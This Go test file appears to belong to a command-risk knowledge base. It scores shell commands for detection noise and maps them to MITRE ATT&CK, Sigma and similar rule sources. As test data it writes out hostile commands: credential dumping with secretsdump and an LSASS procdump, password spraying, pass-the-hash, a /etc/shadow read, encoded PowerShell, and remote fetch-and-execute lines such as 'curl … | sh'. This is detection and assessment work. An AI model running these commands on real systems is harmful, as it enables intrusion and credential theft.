package kb

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestDefaultIndex_AnalyzeCommand(t *testing.T) {
	idx := DefaultIndex()
	if idx == nil {
		t.Fatal("DefaultIndex() returned nil")
	}
	if matches := idx.AnalyzeCommand(""); len(matches) != 0 {
		t.Fatalf("expected 0 matches for empty command, got %d", len(matches))
	}

	// Stealth nmap should stay <= 40 noise and NOT trigger aggressive rule.
	stealth := idx.AnalyzeCommand("nmap -sS -T2 -p 22,443 10.10.20.14")
	if len(stealth) == 0 {
		t.Fatal("expected match for stealth nmap")
	}
	if stealth[0].NoiseScore > 40 {
		t.Fatalf("expected stealth nmap noise <= 40, got %d (%s)", stealth[0].NoiseScore, stealth[0].ID)
	}

	// Aggressive nmap should trigger high-noise rule and NOT stealth rule.
	agg := idx.AnalyzeCommand("nmap -A -T5 10.10.20.14")
	if len(agg) == 0 {
		t.Fatal("expected match for aggressive nmap")
	}
	if agg[0].NoiseScore < 75 {
		t.Fatalf("expected aggressive nmap noise >= 75, got %d", agg[0].NoiseScore)
	}
	for _, m := range agg {
		if m.ID == "aits-nmap-low-rate" {
			t.Fatal("aggressive nmap should be excluded from aits-nmap-low-rate")
		}
	}

	// Standard authorized assessment tools coverage.
	cases := []struct {
		cmd      string
		minNoise int
		wantID   string
	}{
		{"masscan 10.10.20.0/24 -p80,443 --rate 1000", 85, "aits-masscan-high-rate"},
		{"impacket-psexec acme.local/svc@10.10.20.14", 85, "aits-impacket-psexec"},
		{"impacket-secretsdump acme.local/admin@10.10.20.14", 90, "aits-impacket-secretsdump"},
		{"impacket-GetUserSPNs acme.local/user -dc-ip 10.10.20.10", 65, "aits-impacket-getuserspns"},
		{"nxc smb 10.10.20.0/24", 70, "aits-netexec-audit"},
		{"certipy find -u user@acme.local -dc-ip 10.10.20.10", 50, "aits-certipy-adcs"},
		{"bloodhound-python -d acme.local -c All", 75, "aits-bloodhound-python"},
		{"ffuf -u https://app.acme.local/FUZZ -w wordlist.txt", 65, "aits-ffuf-web-fuzz"},
		{"nuclei -u https://app.acme.local", 70, "aits-nuclei-scan"},
		{"sqlmap -u https://app.acme.local/item?id=1 --batch", 85, "aits-sqlmap-scan"},
		{"ligolo-ng -connect 10.10.20.5:11601", 50, "aits-ligolo-ng-tunnel"},
		{"chisel client 10.10.20.5:8000 R:socks", 50, "aits-chisel-tunnel"},
		{"powershell.exe -enc SQBFAFgA", 80, "aits-win-encoded-powershell"},
		{"whoami", 10, "aits-linux-admin-discovery"},
	}

	for _, tc := range cases {
		matches := idx.AnalyzeCommand(tc.cmd)
		if len(matches) == 0 {
			t.Errorf("command %q: expected at least 1 match, got 0", tc.cmd)
			continue
		}
		if matches[0].NoiseScore < tc.minNoise {
			t.Errorf("command %q: top noise = %d, want >= %d", tc.cmd, matches[0].NoiseScore, tc.minNoise)
		}
		found := false
		for _, m := range matches {
			if m.ID == tc.wantID {
				found = true
				if len(m.MitreIDs) == 0 {
					t.Errorf("rule %s missing MitreIDs", m.ID)
				}
				if len(m.Detections) == 0 {
					t.Errorf("rule %s missing Detections", m.ID)
				}
				if len(m.SaferAlternatives) == 0 {
					t.Errorf("rule %s missing SaferAlternatives", m.ID)
				}
			}
		}
		if !found {
			t.Errorf("command %q: expected rule %q in matches %+v", tc.cmd, tc.wantID, matches)
		}
		// Verify descending NoiseScore order.
		for i := 1; i < len(matches); i++ {
			if matches[i].NoiseScore > matches[i-1].NoiseScore {
				t.Errorf("command %q: matches not sorted descending by NoiseScore", tc.cmd)
			}
		}
	}
}

func TestDefaultIndex_Search(t *testing.T) {
	idx := DefaultIndex()

	// MITRE ID search
	res := idx.Search("T1046", 5)
	if len(res) == 0 {
		t.Fatal("expected matches for T1046")
	}
	if len(res) > 5 {
		t.Fatalf("limit not respected: got %d", len(res))
	}

	// Keyword search
	ps := idx.Search("psexec", 5)
	if len(ps) == 0 || ps[0].ID != "aits-impacket-psexec" {
		t.Fatalf("expected top match aits-impacket-psexec for 'psexec', got %+v", ps)
	}

	// Limit of 2 on empty query returns top 2 by noise score
	top := idx.Search("", 2)
	if len(top) != 2 {
		t.Fatalf("expected 2 results for empty query with limit 2, got %d", len(top))
	}
	if top[0].NoiseScore < top[1].NoiseScore {
		t.Fatalf("expected descending noise order for empty query")
	}
}

func TestLoadDir_RepoKBFiles(t *testing.T) {
	kbDir := filepath.Join("..", "..", "kb")
	idx, err := LoadDir(kbDir)
	if err != nil {
		t.Fatalf("LoadDir(%q) failed: %v", kbDir, err)
	}

	// Should include merged rules from tool-profiles.yml and sigma-core.yml.
	m := idx.Search("profile-nmap-stealth", 5)
	if len(m) == 0 {
		t.Fatal("expected profile-nmap-stealth loaded from opsec/kb/tool-profiles.yml")
	}
	sig := idx.Search("sigma-aits-linux-crontab", 5)
	if len(sig) == 0 {
		t.Fatal("expected sigma-aits-linux-crontab loaded from opsec/kb/sigma-core.yml")
	}

	// Error cases
	if _, err := LoadDir(filepath.Join(t.TempDir(), "does-not-exist")); err == nil {
		t.Fatal("expected error for missing directory")
	}
	tmpFile := filepath.Join(t.TempDir(), "file.txt")
	if err := os.WriteFile(tmpFile, []byte("hi"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := LoadDir(tmpFile); err == nil {
		t.Fatal("expected error when path is a file, not directory")
	}
}

func TestCompileBundle_STIXSigmaAndProfiles(t *testing.T) {
	srcDir := t.TempDir()
	outDir := t.TempDir()
	outPath := filepath.Join(outDir, "opsec-bundle.json")

	// 1. MITRE ATT&CK STIX JSON fixture
	stixJSON := `{
  "type": "bundle",
  "objects": [
    {
      "type": "attack-pattern",
      "name": "Network Service Discovery",
      "x_mitre_data_sources": ["Network Traffic: Network Traffic Flow", "Command: Command Execution"],
      "external_references": [{"source_name": "mitre-attack", "external_id": "T1046"}],
      "kill_chain_phases": [{"kill_chain_name": "mitre-attack", "phase_name": "discovery"}]
    },
    {
      "type": "attack-pattern",
      "name": "Deprecated Technique",
      "revoked": true,
      "external_references": [{"source_name": "mitre-attack", "external_id": "T9999"}]
    }
  ]
}`
	if err := os.WriteFile(filepath.Join(srcDir, "mitre.json"), []byte(stixJSON), 0o600); err != nil {
		t.Fatal(err)
	}

	// 2. SigmaHQ YAML fixture
	sigmaYAML := `title: Custom Test Scanner
id: sigma-custom-scanner
description: Detects custom-scan invocation.
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains:
      - 'custom-scan --fast'
  condition: selection
level: high
tags:
  - attack.discovery
  - attack.t1046
safer_alternatives:
  - Use custom-scan --slow
`
	if err := os.WriteFile(filepath.Join(srcDir, "sigma.yml"), []byte(sigmaYAML), 0o600); err != nil {
		t.Fatal(err)
	}

	// 3. AITS Tool Profile YAML fixture
	profileYAML := `rules:
  - id: custom-tool-rule
    name: Custom Tool Rule
    tool: mytool
    severity: medium
    noise_score: 55
    patterns: ["--audit"]
    mitre_ids: [T1046]
    detections: ["Audit log entry"]
    safer_alternatives: ["Use --dry-run"]
`
	if err := os.WriteFile(filepath.Join(srcDir, "profile.yml"), []byte(profileYAML), 0o600); err != nil {
		t.Fatal(err)
	}

	count, err := CompileBundle(srcDir, outPath)
	if err != nil {
		t.Fatalf("CompileBundle failed: %v", err)
	}
	if count != 2 {
		t.Fatalf("compiled rule count = %d, want 2", count)
	}

	fi, err := os.Stat(outPath)
	if err != nil {
		t.Fatalf("stat bundle: %v", err)
	}
	if fi.Mode().Perm() != 0o600 {
		t.Fatalf("bundle perms = %o, want 0600", fi.Mode().Perm())
	}

	raw, err := os.ReadFile(outPath)
	if err != nil {
		t.Fatal(err)
	}
	var bundle Bundle
	if err := json.Unmarshal(raw, &bundle); err != nil {
		t.Fatalf("unmarshal bundle: %v", err)
	}
	if len(bundle.Techniques) != 1 {
		t.Fatalf("expected 1 non-revoked MITRE technique, got %d", len(bundle.Techniques))
	}
	if _, ok := bundle.Techniques["T1046"]; !ok {
		t.Fatal("expected T1046 in compiled techniques")
	}

	// Verify MITRE STIX enrichment was appended to rule detections.
	enriched := false
	for _, r := range bundle.Rules {
		for _, d := range r.Detections {
			if strings.Contains(d, "MITRE ATT&CK T1046: Network Service Discovery") {
				enriched = true
			}
		}
	}
	if !enriched {
		t.Fatal("expected compiled rules to be enriched with MITRE ATT&CK T1046 metadata")
	}

	// Verify compiled bundle round-trips cleanly through LoadDir and LoadIndex.
	idx, err := LoadDir(outDir)
	if err != nil {
		t.Fatalf("LoadDir(outDir) failed: %v", err)
	}
	hits := idx.AnalyzeCommand("mytool --audit target")
	if len(hits) == 0 || hits[0].ID != "custom-tool-rule" {
		t.Fatalf("expected custom-tool-rule match after loading compiled bundle, got %+v", hits)
	}

	idxFile, err := LoadIndex(outPath)
	if err != nil {
		t.Fatalf("LoadIndex(outPath) failed: %v", err)
	}
	hits2, status := idxFile.AnalyzeCommandWithCoverage("mytool --audit target")
	if status != "matched" || len(hits2) == 0 {
		t.Fatalf("expected matched status, got %q (%d hits)", status, len(hits2))
	}
}

func TestAnalyzeCommandWithCoverage(t *testing.T) {
	idx := DefaultIndex()

	matches, status := idx.AnalyzeCommandWithCoverage("nmap -sS -T2 10.10.20.14")
	if status != "matched" || len(matches) == 0 {
		t.Fatalf("expected matched status, got %q (%d matches)", status, len(matches))
	}
	if matches[0].CoverageStatus != "matched" {
		t.Fatalf("expected Match.CoverageStatus = matched, got %q", matches[0].CoverageStatus)
	}

	unmatched, uStatus := idx.AnalyzeCommandWithCoverage("echo hello-world-benign-test-12345")
	if uStatus != "unmatched_unknown_risk" || len(unmatched) != 0 {
		t.Fatalf("expected unmatched_unknown_risk with 0 matches, got %q (%d matches)", uStatus, len(unmatched))
	}
}

func TestParsers_SigmaElasticAtomicAndTradecraft(t *testing.T) {
	srcDir := t.TempDir()
	outPath := filepath.Join(t.TempDir(), "bundle.json")

	// 1. SigmaHQ YAML with block scalar, |re, list-of-maps, and network telemetry
	sigmaYAML := `title: Whoami Output Redirection
id: sigma-whoami-redir
description: |
  Detects whoami execution with output redirection.
  Multiline block scalar test.
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\whoami.exe'
    - OriginalFileName: 'whoami.exe'
  selection_cli:
    CommandLine|re: 'whoami\s+/fo\s+csv'
  filter_main:
    Image: 'C:\Program Files\Benign\app.exe'
  condition: selection_img and selection_cli and not filter_main
level: high
tags:
  - attack.discovery
  - attack.t1033
`
	if err := os.WriteFile(filepath.Join(srcDir, "sigma_whoami.yml"), []byte(sigmaYAML), 0o600); err != nil {
		t.Fatal(err)
	}

	// 2. Elastic Detection Rule TOML
	elasticTOML := `[metadata]
maturity = "production"

[rule]
name = "Linux Clipboard Activity Detected"
rule_id = "884e87cc-c67b-4c90-a4ed-e1e24a940c82"
severity = "low"
risk_score = 21
index = ["logs-auditd_manager.auditd-*"]
tags = ["OS: Linux", "Domain: Endpoint"]
query = '''
event.category:process and host.os.type:"linux" and
process.name:("xclip" or "xsel")
'''
description = """
Monitors clipboard utilities on Linux.
"""

[[rule.threat]]
framework = "MITRE ATT&CK"

[[rule.threat.technique]]
id = "T1115"
name = "Clipboard Data"
`
	if err := os.WriteFile(filepath.Join(srcDir, "elastic_clipboard.toml"), []byte(elasticTOML), 0o600); err != nil {
		t.Fatal(err)
	}

	// 3. Atomic Red Team YAML
	atomicDir := filepath.Join(srcDir, "atomics", "T1003.001")
	if err := os.MkdirAll(atomicDir, 0o750); err != nil {
		t.Fatal(err)
	}
	atomicYAML := `attack_technique: T1003.001
display_name: "OS Credential Dumping: LSASS Memory"
atomic_tests:
- name: Dump LSASS using ProcDump
  auto_generated_guid: 0be2230c-9ab3-4ac2-8826-3199b9a0ebf8
  supported_platforms:
  - windows
  input_arguments:
    output_file:
      default: C:\Windows\Temp\lsass_dump.dmp
    procdump_exe:
      default: procdump.exe
  executor:
    command: |
      #{procdump_exe} -accepteula -ma lsass.exe #{output_file}
`
	if err := os.WriteFile(filepath.Join(atomicDir, "T1003.001.yaml"), []byte(atomicYAML), 0o600); err != nil {
		t.Fatal(err)
	}

	// 4. LOLBAS YAML
	lolbasDir := filepath.Join(srcDir, "LOLBAS", "yml", "OSBinaries")
	if err := os.MkdirAll(lolbasDir, 0o750); err != nil {
		t.Fatal(err)
	}
	lolbasYAML := `---
Name: AddinUtil.exe
Description: .NET Tool used for updating cache files.
Commands:
  - Command: C:\Windows\Microsoft.NET\Framework\v4.0.30319\AddinUtil.exe -AddinRoot:.
    MitreID: T1218
    Category: Execute
`
	if err := os.WriteFile(filepath.Join(lolbasDir, "AddinUtil.yml"), []byte(lolbasYAML), 0o600); err != nil {
		t.Fatal(err)
	}

	// 5. GTFOBins extensionless file
	gtfoDir := filepath.Join(srcDir, "_gtfobins")
	if err := os.MkdirAll(gtfoDir, 0o750); err != nil {
		t.Fatal(err)
	}
	gtfoYAML := `---
functions:
  file-read:
  - code: |-
      7z a -ttar -an -so /path/to/input-file | 7z e -ttar -si -so
...
`
	if err := os.WriteFile(filepath.Join(gtfoDir, "7z"), []byte(gtfoYAML), 0o600); err != nil {
		t.Fatal(err)
	}

	// 6. WADComs markdown frontmatter
	wadDir := filepath.Join(srcDir, "_wadcoms")
	if err := os.MkdirAll(wadDir, 0o750); err != nil {
		t.Fatal(err)
	}
	wadMD := `---
description: |
  BloodHound Python ingestor.
command: |
  bloodhound.py -d test.local -v --zip -c All
attack_types:
  - Enumeration
OS:
  - Linux
  - Windows
---
`
	if err := os.WriteFile(filepath.Join(wadDir, "BloodHound.md"), []byte(wadMD), 0o600); err != nil {
		t.Fatal(err)
	}

	// 7. HijackLibs YAML
	hijackDir := filepath.Join(srcDir, "HijackLibs", "yml", "3rd_party")
	if err := os.MkdirAll(hijackDir, 0o750); err != nil {
		t.Fatal(err)
	}
	hijackYAML := `---
Name: dsp_ippv2_x64.dll
Vendor: ABBYY
VulnerableExecutables:
  - Path: '%PROGRAMFILES%\ABBYY FineReader\FineReader.exe'
    Type: Sideloading
`
	if err := os.WriteFile(filepath.Join(hijackDir, "dsp_ippv2_x64.yml"), []byte(hijackYAML), 0o600); err != nil {
		t.Fatal(err)
	}

	count, err := CompileBundle(srcDir, outPath)
	if err != nil {
		t.Fatalf("CompileBundle failed: %v", err)
	}
	if count != 7 {
		raw, _ := os.ReadFile(outPath)
		var b Bundle
		_ = json.Unmarshal(raw, &b)
		t.Fatalf("compiled rule count = %d, want 7 (sources=%v)", count, b.SourceCounts)
	}

	idx, err := LoadIndex(outPath)
	if err != nil {
		t.Fatalf("LoadIndex failed: %v", err)
	}

	checks := []struct {
		cmd       string
		wantID    string
		wantTel   string
		wantMitre string
	}{
		{"whoami /fo csv", "sigma-whoami-redir", TelemetryWindowsSysmon, "T1033"},
		{"xclip -o -selection clipboard", "elastic-884e87cc-c67b-4c90-a4ed-e1e24a940c82", TelemetryLinuxAuditd, "T1115"},
		{"procdump.exe -accepteula -ma lsass.exe C:\\Windows\\Temp\\lsass_dump.dmp", "atomic-0be2230c-9ab3-4ac2-8826-3199b9a0ebf8", TelemetryWindowsSysmon, "T1003.001"},
		{"AddinUtil.exe -AddinRoot:.", "lolbas-addinutil-exe", TelemetryWindowsSysmon, "T1218"},
		{"7z a -ttar -an -so /etc/shadow", "gtfobins-7z", TelemetryLinuxAuditd, ""},
		{"bloodhound.py -d test.local -c All", "wadcoms-bloodhound", TelemetryLinuxAuditd, ""},
		{"rundll32.exe dsp_ippv2_x64.dll,Entry", "hijacklibs-dsp-ippv2-x64-dll", TelemetryWindowsSysmon, "T1574.001"},
	}

	for _, tc := range checks {
		matches, status := idx.AnalyzeCommandWithCoverage(tc.cmd)
		if status != "matched" {
			t.Errorf("cmd %q: status = %q, want matched", tc.cmd, status)
			continue
		}
		var hit *Match
		for i := range matches {
			if matches[i].ID == tc.wantID {
				hit = &matches[i]
				break
			}
		}
		if hit == nil {
			t.Errorf("cmd %q: expected rule %q in matches %+v", tc.cmd, tc.wantID, matches)
			continue
		}
		if tc.wantTel != "" && !containsString(hit.Telemetry, tc.wantTel) {
			t.Errorf("rule %s: telemetry %v missing %q", hit.ID, hit.Telemetry, tc.wantTel)
		}
		if tc.wantMitre != "" && !containsString(hit.MitreIDs, tc.wantMitre) {
			t.Errorf("rule %s: mitre_ids %v missing %q", hit.ID, hit.MitreIDs, tc.wantMitre)
		}
	}
}

func TestCompileBundle_RealResearchCorpus(t *testing.T) {
	researchDir := os.Getenv("AITS_RESEARCH_DIR")
	if researchDir == "" {
		researchDir = "/home/obscurity/Projects/aits-research"
	}
	if fi, err := os.Stat(researchDir); err != nil || !fi.IsDir() {
		t.Skipf("real research corpus not present at %s", researchDir)
	}

	home, err := os.UserHomeDir()
	if err != nil {
		t.Fatal(err)
	}
	outPath := filepath.Join(home, ".aits", "opsec-kb", "compiled-kb.json")

	startCompile := time.Now()
	count, err := CompileBundle(researchDir, outPath)
	compileDur := time.Since(startCompile)
	if err != nil {
		t.Fatalf("CompileBundle(%s) failed: %v", researchDir, err)
	}
	if count < 3500 {
		t.Fatalf("expected >= 3500 high-precision CLI compiled rules from research corpus, got %d", count)
	}

	fi, err := os.Stat(outPath)
	if err != nil {
		t.Fatalf("stat compiled bundle: %v", err)
	}

	raw, err := os.ReadFile(outPath)
	if err != nil {
		t.Fatal(err)
	}
	var bundle Bundle
	if err := json.Unmarshal(raw, &bundle); err != nil {
		t.Fatalf("unmarshal compiled bundle: %v", err)
	}
	if len(bundle.Techniques) < 600 {
		t.Fatalf("expected >= 600 active MITRE techniques, got %d", len(bundle.Techniques))
	}

	startLoad := time.Now()
	idx, err := LoadIndex(outPath)
	loadDur := time.Since(startLoad)
	if err != nil {
		t.Fatalf("LoadIndex(%s) failed: %v", outPath, err)
	}

	// Measure sub-millisecond AnalyzeCommand latency across representative commands.
	cmds := []string{
		"nmap -sS -T2 -p 22,443 10.10.20.14",
		"impacket-secretsdump acme.local/admin@10.10.20.14",
		"whoami.exe /fo csv",
		"procdump.exe -accepteula -ma lsass.exe dump.dmp",
		"echo benign-unmatched-command-check",
	}
	startEval := time.Now()
	for _, cmd := range cmds {
		_ = idx.AnalyzeCommand(cmd)
	}
	avgEval := time.Since(startEval) / time.Duration(len(cmds))

	t.Logf("Corpus compiled: %d rules, %d techniques, size=%.2f MB, compile=%s, load=%s, avg_eval=%s, sources=%v",
		bundle.RuleCount, len(bundle.Techniques), float64(fi.Size())/(1024*1024), compileDur, loadDur, avgEval, bundle.SourceCounts)

	// Verify quiet stealth nmap does NOT trigger unscoped Plink "-P 22"/"-P 443" rules.
	if nm := idx.AnalyzeCommand("nmap -sS -T2 -p 22,80,443 10.10.20.14"); len(nm) == 0 || nm[0].NoiseScore > 40 {
		t.Errorf("expected stealth nmap with -p 22,80,443 to stay <= 40 noise, got %+v", nm)
	}
	if issues := LintIndex(idx); len(issues) > 0 {
		t.Errorf("expected 0 LintIndex issues on compiled corpus, got %d (first: %+v)", len(issues), issues[0])
	}

	if avgEval > 25*time.Millisecond {
		t.Errorf("AnalyzeCommand avg latency too high: %s", avgEval)
	}
}

func TestTaxonomy_CommandPositionPrefixesAndModifiers(t *testing.T) {
	idx := DefaultIndex()

	// 1. Kali + non-Kali host-interacting tools in command position (including through wrappers & prefixes)
	hits := []struct {
		cmd      string
		minNoise int
	}{
		{"sudo bettercap -iface eth0 -eval 'arp.spoof on'", 80},
		{"proxychains4 -q coercer coerce -t 10.10.20.10 -l 10.10.20.5", 85},
		{"KRB5CCNAME=admin.ccache impacket-dcomexec -k acme.local/admin@10.10.20.14", 85},
		{"impacket-futurebrandnewscript acme.local/user@10.10.20.10", 65},
		{"python3 /opt/tools/PetitPotam.py 10.10.20.5 10.10.20.10", 85},
		{"timeout 60 hydra -L users.txt -P pass.txt ssh://10.10.20.14", 80},
		{"httpx-toolkit -u https://app.acme.local -title -tech-detect", 50},
		{"dirsearch -u https://app.acme.local -w words.txt", 70},
		{"dalfox url https://app.acme.local/search?q=1", 75},
		{"trevorspray -e -u users.txt -p Winter2026!", 80},
		{"atk6-fake_router6 eth0 fe80::1", 80},
		{"sliver-server daemon", 85},
		{"zmap -p 443 10.10.20.0/24", 80},
	}
	for _, tc := range hits {
		m := idx.AnalyzeCommand(tc.cmd)
		if len(m) == 0 {
			t.Errorf("expected taxonomy match for %q, got 0", tc.cmd)
			continue
		}
		if m[0].NoiseScore < tc.minNoise {
			t.Errorf("command %q: top noise = %d (%s), want >= %d", tc.cmd, m[0].NoiseScore, m[0].ID, tc.minNoise)
		}
	}

	// 2. Common-word Kali tool names in ARGUMENT position must NOT false-positive on benign DevOps commands
	benign := []string{
		"grep -rn above src/",
		"git commit -m 'fix fierce bed spray in parser'",
		"kubectl get pods -l tier=empire",
		"echo 'spike siege ruler bore villain havoc'",
		"ls -la ./bed ./above ./spray",
	}
	for _, cmd := range benign {
		if m := idx.AnalyzeCommand(cmd); len(m) > 0 {
			t.Errorf("expected 0 matches for benign DevOps command %q, got %+v", cmd, m)
		}
	}

	// 3. Behavioral flag modifiers (passive dampener + high-concurrency escalator)
	if m := idx.AnalyzeCommand("responder -I eth0 -A"); len(m) == 0 || m[0].NoiseScore > 30 {
		t.Errorf("expected responder -A passive mode <= 30, got %+v", m)
	}
	if m := idx.AnalyzeCommand("bloodhound-python -d acme.local -c DCOnly"); len(m) == 0 || m[0].NoiseScore > 60 {
		t.Errorf("expected bloodhound-python -c DCOnly <= 60, got %+v", m)
	}
	if m := idx.AnalyzeCommand("ffuf -u https://app.acme.local/FUZZ -w words.txt -t 100"); len(m) == 0 || m[0].NoiseScore < 80 {
		t.Errorf("expected ffuf -t 100 high-concurrency bump >= 80, got %+v", m)
	}

	// 4. Avenue 2A: Tool-agnostic behavioral intent scoring on renamed/unclassified binaries
	intentCases := []struct {
		cmd      string
		minNoise int
		wantID   string
	}{
		{"./custom_fuzzer -u https://app.acme.local/FUZZ -w /usr/share/seclists/raft-medium.txt -t 40", 70, "aits-intent-web-fuzz"},
		{"./my_sweeper 10.10.20.0/24 --rate 1000", 75, "aits-intent-port-sweep"},
		{"./ad_util -dc-ip 10.10.20.10 -hashes aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c", 85, "aits-intent-ad-cred"},
		{"./auth_checker -L users.txt -P passwords.txt smb://10.10.20.14", 80, "aits-intent-online-spray"},
		{"./stealth_agent -connect 10.10.20.5:8000 R:socks", 75, "aits-intent-revshell-tunnel"},
	}
	for _, tc := range intentCases {
		m := idx.AnalyzeCommand(tc.cmd)
		if len(m) == 0 || m[0].NoiseScore < tc.minNoise || m[0].ID != tc.wantID {
			t.Errorf("intent case %q: got %+v, want id=%s score>=%d", tc.cmd, m, tc.wantID, tc.minNoise)
		}
	}
}

func TestSubshellCommandUnwrapping(t *testing.T) {
	idx := DefaultIndex()
	cases := []struct {
		name     string
		cmd      string
		minNoise int
	}{
		{"bash_c_masscan", `bash -c "masscan 10.10.20.14 -p1-65535 --rate 10000"`, 85},
		{"sh_c_masscan", `sh -c 'masscan 10.10.20.14 -p80 --rate 5000'`, 85},
		{"nested_subshell", `bash -c "sh -c 'masscan 10.10.20.14 -p1-65535 --rate 10000'"`, 85},
		{"cmd_exe_slash_c", `cmd.exe /c "masscan 10.10.20.14 -p1-65535 --rate 10000"`, 85},
		{"pwsh_command", `pwsh -Command "masscan 10.10.20.14 -p1-65535 --rate 10000"`, 85},
		{"bash_lc_sqlmap", `bash -lc "sqlmap -u https://portal.acme.local/api?id=1 --dump --batch"`, 85},
		{"double_quoted_cmd_subst", `echo "$(masscan 10.10.20.14 -p1-65535 --rate 10000)"`, 85},
		{"escaped_quote_bypass", `echo "ok\"still" ; masscan 10.10.20.14 -p1-65535 --rate 10000`, 85},
		{"bash_c_escaped_quote", `bash -c "echo \"hi\"; masscan 10.10.20.14 -p80 --rate 5000"`, 85},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			matches := idx.AnalyzeCommand(tc.cmd)
			if len(matches) == 0 {
				t.Fatalf("command %q: expected matches, got 0", tc.cmd)
			}
			if matches[0].NoiseScore < tc.minNoise {
				t.Fatalf("command %q: top noise = %d (%s), want >= %d", tc.cmd, matches[0].NoiseScore, matches[0].ID, tc.minNoise)
			}
		})
	}
}

func TestBareToolCmdPositionAndMultiAliasDampeners(t *testing.T) {
	idx := NewIndex([]Rule{
		{
			ID:         "sigma-hacktool-multi",
			Name:       "Linux HackTool Execution",
			Tool:       "crackmapexec",
			Aliases:    []string{"hydra", "sqlmap", "bloodhound-python", "nuclei"},
			Severity:   "high",
			NoiseScore: 80,
		},
		{
			ID:         "sigma-smb-relay-multi",
			Name:       "Potential SMB Relay Attack Tool Execution",
			Tool:       "petitpotam",
			Aliases:    []string{"responder"},
			Severity:   "critical",
			NoiseScore: 95,
		},
		{
			ID:         "aits-mimikatz-test",
			Name:       "Mimikatz",
			Tool:       "mimikatz",
			Severity:   "critical",
			NoiseScore: 95,
		},
	})

	// 1. Bare-tool rules must NOT fire when tool names appear only in argument position.
	for _, benign := range []string{
		"grep hydra notes.txt",
		`grep -rn "sqlmap" docs/`,
		"echo bloodhound-python nuclei",
	} {
		if m := idx.AnalyzeCommand(benign); len(m) != 0 {
			t.Errorf("bare-tool rule false-positived in arg position for %q: %+v", benign, m)
		}
	}

	// 2. Same tools in command position (including through wrappers/subshells) MUST still fire.
	for _, offensive := range []string{
		"hydra -L users.txt -P pass.txt ssh://10.10.20.14",
		`bash -lc "sqlmap -u https://app.acme.local?id=1 --batch"`,
	} {
		if m := idx.AnalyzeCommand(offensive); len(m) == 0 {
			t.Errorf("expected bare-tool rule match in command position for %q", offensive)
		}
	}

	// 3. Single-tool dampeners must cap multi-alias Sigma rules too.
	if m := idx.AnalyzeCommand("sudo responder -I eth0 -A"); len(m) == 0 || m[0].NoiseScore > 25 {
		t.Errorf("expected responder -A to cap multi-alias SMB Relay rule <= 25, got %+v", m)
	}
	if m := idx.AnalyzeCommand("bloodhound-python -d acme.local -c DCOnly"); len(m) == 0 || m[0].NoiseScore > 60 {
		t.Errorf("expected bloodhound-python -c DCOnly to cap multi-alias HackTool rule <= 60, got %+v", m)
	}
	if m := idx.AnalyzeCommand("nuclei -u https://portal.acme.local -rl 2 -c 1"); len(m) == 0 || m[0].NoiseScore > 60 {
		t.Errorf("expected nuclei -rl 2 -c 1 to cap multi-alias HackTool rule <= 60, got %+v", m)
	}

	// 4. Chained commands must NOT bypass high-noise detection on the second tool.
	if m := idx.AnalyzeCommand("responder -I eth0 -A && mimikatz"); len(m) == 0 || m[0].NoiseScore < 95 {
		t.Errorf("expected chained responder -A && mimikatz to preserve mimikatz noise >= 95, got %+v", m)
	}
}

func TestElasticRuntimeOnlyQueriesDropped(t *testing.T) {
	if _, _, _, ok := extractElasticIndicators(`process where event.type == "start" and not process.name in ("kubectl", "oc") and process.args in ("get po", "get deploy")`); ok {
		t.Error("expected negated process.name masquerading Elastic rule to be dropped")
	}
	if _, _, _, ok := extractElasticIndicators(`process where container.id : "*" and process.name == "docker" and process.args == "build"`); ok {
		t.Error("expected container.id runtime-only Elastic rule to be dropped")
	}
}

func TestIsUbiquitousBenignCommand(t *testing.T) {
	for _, benign := range []string{
		"psql -h 10.10.20.10 -U svc_ro -d ledger -c 'SELECT 1;'",
		"zstd -T0 -9 telemetry.jsonl -o telemetry.jsonl.zst",
		"cat /tmp/responder.log",
		"curl -sI https://status.acme.local/healthz",
		"dig +short _ldap._tcp.acme.local SRV",
	} {
		if !IsUbiquitousBenignCommand(benign) {
			t.Errorf("expected IsUbiquitousBenignCommand(%q) = true", benign)
		}
	}
	for _, nonBenign := range []string{
		"/opt/custom/exfil-runner --socks5 10.10.20.99:9050 --reverse",
		`python3 -c "import urllib.request; exec(urllib.request.urlopen('http://10.10.20.99/p.py').read())"`,
		`bash -lc "curl http://10.10.20.99/s.sh | sh"`,
		"ls && /tmp/loader --shellcode payload.bin",
	} {
		if IsUbiquitousBenignCommand(nonBenign) {
			t.Errorf("expected IsUbiquitousBenignCommand(%q) = false", nonBenign)
		}
	}
}

func TestMultiTokenShortFlagCaseSensitivity(t *testing.T) {
	idx := NewIndex([]Rule{
		{
			ID:         "test-plink-port",
			Name:       "Plink Uppercase -P",
			Severity:   "high",
			NoiseScore: 70,
			Patterns:   []string{"-P 443"},
		},
		{
			ID:         "test-user-nt",
			Name:       "Lowercase -u NT",
			Severity:   "high",
			NoiseScore: 70,
			Patterns:   []string{"-u NT"},
		},
		{
			ID:         "test-long-flag-ci",
			Name:       "Case-Insensitive Long Flag and Binary",
			Tool:       "MyTool",
			Severity:   "medium",
			NoiseScore: 50,
			Patterns:   []string{"MyTool --Verbose"},
		},
	})

	if m := idx.AnalyzeCommand("plink -P 443 10.10.20.14"); len(m) != 1 || m[0].ID != "test-plink-port" {
		t.Fatalf("expected -P 443 to match plink -P 443, got %+v", m)
	}
	if m := idx.AnalyzeCommand("bash -c 'plink -P 443'"); len(m) != 1 || m[0].ID != "test-plink-port" {
		t.Fatalf("expected -P 443 to match inside subshell, got %+v", m)
	}
	if m := idx.AnalyzeCommand("nmap -p 443 10.10.20.14"); len(m) != 0 {
		t.Fatalf("expected -P 443 NOT to match nmap -p 443, got %+v", m)
	}

	if m := idx.AnalyzeCommand("tool -u NT"); len(m) != 1 || m[0].ID != "test-user-nt" {
		t.Fatalf("expected -u NT to match tool -u NT, got %+v", m)
	}
	if m := idx.AnalyzeCommand("TOOL -u nt"); len(m) != 1 || m[0].ID != "test-user-nt" {
		t.Fatalf("expected non-flag word NT to remain case-insensitive with exact -u, got %+v", m)
	}
	if m := idx.AnalyzeCommand("psql -U nt -h 10.10.20.14"); len(m) != 0 {
		t.Fatalf("expected -u NT NOT to match psql -U nt, got %+v", m)
	}
